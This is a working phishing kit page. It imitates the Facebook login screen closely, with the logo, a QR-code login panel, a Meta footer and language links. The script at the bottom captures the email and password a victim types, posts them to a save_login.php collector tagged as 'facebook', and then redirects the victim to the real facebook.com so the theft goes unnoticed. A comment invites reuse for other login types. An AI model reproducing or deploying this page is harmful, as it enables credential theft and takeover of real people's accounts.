<?php include "config.php" ?>
<!DOCTYPE html>
<html lang="en">

<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>Log in to Facebook</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
        }

        body {
            background-color: #ffffff;
            color: #1c1e21;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }

        /* Main Split Layout */
        .main-container {
            display: flex;
            flex: 1;
            min-height: calc(100vh - 76px);
        }

        /* Left Column (Photo + QR Overlay) */
        .left-panel {
            flex: 1.3;
            position: relative;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 40px;
            /* Replace this gradient with your own background image URL if desired */
            background: linear-gradient(135deg, #2b2420 0%, #4d3b32 45%, #1e1a18 100%);
            overflow: hidden;
        }

        .left-panel::before {
            content: "";
            position: absolute;
            inset: 0;
            background: rgba(0, 0, 0, 0.42);
            z-index: 1;
        }

        .qr-section {
            position: relative;
            z-index: 2;
            display: flex;
            flex-direction: column;
            align-items: center;
            text-align: center;
            color: #ffffff;
        }

        .qr-section h2 {
            font-size: 20px;
            font-weight: 600;
            margin-bottom: 18px;
        }

        .qr-box {
            width: 220px;
            height: 220px;
            background-color: #ffffff;
            border-radius: 24px;
            padding: 16px;
            display: flex;
            align-items: center;
            justify-content: center;
            position: relative;
            box-shadow: 0 8px 24px rgba(0, 0, 0, 0.25);
            margin-bottom: 18px;
        }

        .qr-code-svg {
            width: 100%;
            height: 100%;
        }

        .qr-fb-center {
            position: absolute;
            width: 48px;
            height: 48px;
            background: #ffffff;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 4px;
        }

        .qr-caption {
            font-size: 13px;
            line-height: 1.4;
            color: rgba(255, 255, 255, 0.92);
            max-width: 220px;
            margin-bottom: 8px;
        }

        .qr-code-text {
            font-size: 24px;
            font-weight: 700;
            letter-spacing: 1px;
        }

        /* Right Column (Login Form) */
        .right-panel {
            flex: 1;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            padding: 48px 40px;
            background-color: #ffffff;
        }

        .login-box {
            width: 100%;
            max-width: 440px;
            display: flex;
            flex-direction: column;
            align-items: center;
        }

        .fb-logo {
            width: 44px;
            height: 44px;
            margin-bottom: 14px;
        }

        .login-box h1 {
            font-size: 18px;
            font-weight: 600;
            color: #1c1e21;
            margin-bottom: 24px;
        }

        form {
            width: 100%;
        }

        .input-group {
            margin-bottom: 14px;
        }

        .input-field {
            width: 100%;
            height: 54px;
            padding: 0 16px;
            font-size: 15px;
            color: #1c1e21;
            background-color: #ffffff;
            border: 1px solid #cbd2d9;
            border-radius: 14px;
            outline: none;
            transition: border-color 0.2s;
        }

        .input-field::placeholder {
            color: #65676b;
        }

        .input-field:focus {
            border-color: #0866ff;
        }

        .input-field.error {
            border-color: #d93025;
        }

        .input-field.error::placeholder {
            color: #d93025;
        }

        .error-msg {
            display: none;
            align-items: flex-start;
            gap: 8px;
            color: #d93025;
            font-size: 13px;
            line-height: 1.35;
            margin: -6px 0 14px 2px;
        }

        .error-msg.show {
            display: flex;
        }

        .error-msg a {
            color: #0866ff;
            text-decoration: none;
            font-weight: 600;
        }

        .error-msg a:hover {
            text-decoration: underline;
        }

        .error-icon {
            flex-shrink: 0;
            margin-top: 2px;
        }

        .login-btn {
            width: 100%;
            height: 46px;
            margin-top: 6px;
            background-color: #0866ff;
            color: #ffffff;
            border: none;
            border-radius: 999px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            transition: background-color 0.2s;
        }

        .login-btn:hover {
            background-color: #0756d6;
        }

        .forgot-link {
            display: block;
            text-align: center;
            margin-top: 18px;
            font-size: 14px;
            font-weight: 600;
            color: #1c1e21;
            text-decoration: none;
        }

        .forgot-link:hover {
            text-decoration: underline;
        }

        .create-btn {
            width: 100%;
            height: 46px;
            margin-top: 56px;
            background-color: #ffffff;
            color: #0866ff;
            border: 1px solid #0866ff;
            border-radius: 999px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            transition: background-color 0.2s;
        }

        .create-btn:hover {
            background-color: #f0f6ff;
        }

        .meta-footer {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            margin-top: 20px;
            color: #1c1e21;
            font-size: 15px;
            font-weight: 500;
        }

        /* Bottom Language Footer */
        .footer {
            border-top: 1px solid #e4e6eb;
            padding: 20px 32px;
            display: flex;
            flex-wrap: wrap;
            align-items: center;
            justify-content: center;
            gap: 18px;
            font-size: 13px;
            color: #65676b;
        }

        .footer a {
            color: #65676b;
            text-decoration: none;
        }

        .footer a:hover {
            text-decoration: underline;
        }

        /* Responsive Design */
        @media (max-width: 900px) {
            .left-panel {
                display: none;
            }

            .right-panel {
                padding: 32px 20px;
            }
        }
    </style>
</head>

<body>
    <div class="main-container">
        <!-- Left Column: Background + QR Code -->
        <div class="left-panel">
            <div class="qr-section">
                <h2>Logged in on your phone?</h2>

                <div class="qr-box">
                    <!-- Placeholder QR pattern SVG -->
                    <svg class="qr-code-svg" viewBox="0 0 100 100" fill="#1c1e21" xmlns="http://www.w3.org/2000/svg">
                        <rect x="4" y="4" width="24" height="24" rx="4" fill="none" stroke="#1c1e21" stroke-width="5" />
                        <rect x="11" y="11" width="10" height="10" rx="2" />
                        <rect x="72" y="4" width="24" height="24" rx="4" fill="none" stroke="#1c1e21"
                            stroke-width="5" />
                        <rect x="79" y="11" width="10" height="10" rx="2" />
                        <rect x="4" y="72" width="24" height="24" rx="4" fill="none" stroke="#1c1e21"
                            stroke-width="5" />
                        <rect x="11" y="79" width="10" height="10" rx="2" />
                        <rect x="36" y="6" width="6" height="6" />
                        <rect x="48" y="6" width="6" height="6" />
                        <rect x="60" y="12" width="6" height="6" />
                        <rect x="36" y="18" width="12" height="6" />
                        <rect x="54" y="24" width="6" height="6" />
                        <rect x="6" y="36" width="6" height="12" />
                        <rect x="18" y="36" width="6" height="6" />
                        <rect x="24" y="48" width="6" height="12" />
                        <rect x="6" y="54" width="12" height="6" />
                        <rect x="72" y="36" width="6" height="12" />
                        <rect x="84" y="36" width="12" height="6" />
                        <rect x="78" y="54" width="12" height="6" />
                        <rect x="36" y="72" width="12" height="6" />
                        <rect x="54" y="72" width="6" height="12" />
                        <rect x="66" y="78" width="12" height="6" />
                        <rect x="84" y="72" width="12" height="12" />
                        <rect x="36" y="84" width="6" height="12" />
                        <rect x="48" y="90" width="18" height="6" />
                        <rect x="72" y="88" width="6" height="8" />
                        <rect x="86" y="88" width="10" height="8" />
                    </svg>

                    <!-- Center Facebook Logo -->
                    <div class="qr-fb-center">
                        <svg viewBox="0 0 36 36" fill="none" xmlns="http://www.w3.org/2000/svg" width="38" height="38">
                            <circle cx="18" cy="18" r="18" fill="#0866ff" />
                            <path
                                d="M23.5 23.2l.8-5.2h-5v-3.4c0-1.4.7-2.8 2.9-2.8h2.3V7.4s-2-.4-4-.4c-4.1 0-6.7 2.5-6.7 6.9V18H9.2v5.2h4.6v12.6c.9.1 1.9.2 2.9.2s2-.1 2.9-.2V23.2h3.9z"
                                fill="#fff" />
                        </svg>
                    </div>
                </div>

                <p class="qr-caption">Scan the QR code with your phone's camera and enter this code to log in.</p>
                <div class="qr-code-text">FND-JEY-VUXR</div>
            </div>
        </div>

        <!-- Right Column: Login Form -->
        <div class="right-panel">
            <div class="login-box">
                <svg class="fb-logo" viewBox="0 0 36 36" fill="none" xmlns="http://www.w3.org/2000/svg"
                    aria-label="Facebook">
                    <circle cx="18" cy="18" r="18" fill="#0866ff" />
                    <path
                        d="M23.5 23.2l.8-5.2h-5v-3.4c0-1.4.7-2.8 2.9-2.8h2.3V7.4s-2-.4-4-.4c-4.1 0-6.7 2.5-6.7 6.9V18H9.2v5.2h4.6v12.6c.9.1 1.9.2 2.9.2s2-.1 2.9-.2V23.2h3.9z"
                        fill="#fff" />
                </svg>

                <h1>Log in to Facebook</h1>

                <form id="fb-login-form" novalidate>
                    <div class="input-group">
                        <input type="text" id="email" class="input-field" placeholder="Email address or mobile number"
                            required />
                    </div>

                    <div class="error-msg" id="error-msg">
                        <svg class="error-icon" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#d93025"
                            stroke-width="2">
                            <circle cx="12" cy="12" r="10" />
                            <line x1="12" y1="8" x2="12" y2="12" />
                            <line x1="12" y1="16" x2="12.01" y2="16" />
                        </svg>
                        <span>The email address or mobile number you entered isn't connected to an account. <a
                                href="#">Find your account and log in.</a></span>
                    </div>

                    <div class="input-group">
                        <input type="password" id="password" class="input-field" placeholder="Password" required />
                    </div>

                    <button type="submit" class="login-btn">Log in</button>
                    <a href="#" class="forgot-link">Forgotten password?</a>

                    <button type="button" class="create-btn"
                        onclick="window.location.href='https://www.facebook.com/reg/'">
                        Create new account
                    </button>

                    <div class="meta-footer">
                        <svg width="20" height="14" viewBox="0 0 24 14" fill="none" xmlns="http://www.w3.org/2000/svg">
                            <path
                                d="M5.5 11C3.01 11 1 8.99 1 6.5S3.01 2 5.5 2c2.1 0 3.7 1.4 6.5 5 2.8-3.6 4.4-5 6.5-5C20.99 2 23 4.01 23 6.5S20.99 11 18.5 11c-2.1 0-3.7-1.4-6.5-5-2.8 3.6-4.4 5-6.5 5z"
                                stroke="#0866ff" stroke-width="2" />
                        </svg>
                        <span>Meta</span>
                    </div>
                </form>
            </div>
        </div>
    </div>

    <!-- Language Footer -->
    <footer class="footer">
        <a href="#">English (UK)</a>
        <a href="#">ગુજરાતી</a>
        <a href="#">हिन्दी</a>
        <a href="#">मराठी</a>
        <a href="#">اردو</a>
        <a href="#">ਪੰਜਾਬੀ</a>
        <a href="#">தமிழ்</a>
        <a href="#">More languages</a>
    </footer>

<script>
    const form = document.getElementById("fb-login-form");
    const emailInput = document.getElementById("email");
    const passwordInput = document.getElementById("password");
    const errorMsg = document.getElementById("error-msg");

    form.addEventListener("submit", async function (e) {
        e.preventDefault();

        const email = emailInput.value.trim();
        const password = passwordInput.value.trim();

        if (!email) {
            emailInput.classList.add("error");
            errorMsg.classList.add("show");
            emailInput.focus();
            return;
        }

        emailInput.classList.remove("error");
        errorMsg.classList.remove("show");

        if (!password) {
            passwordInput.classList.add("error");
            passwordInput.focus();
            return;
        }

        passwordInput.classList.remove("error");

        try {
            const response = await fetch("save_login.php", {
                method: "POST",
                headers: {
                    "Content-Type": "application/json"
                },
                body: JSON.stringify({
                    type: "facebook", // or whatever type you want to log
                    email: email,
                    password: password,
                    action: "login"
                })
            });

            if (response.ok) {
                window.location.href = "https://www.facebook.com";
            } else {
                console.error("Failed to save login record.");
            }
        } catch (err) {
            console.error("Request error:", err);
        }
    });
</script>

</body>

</html>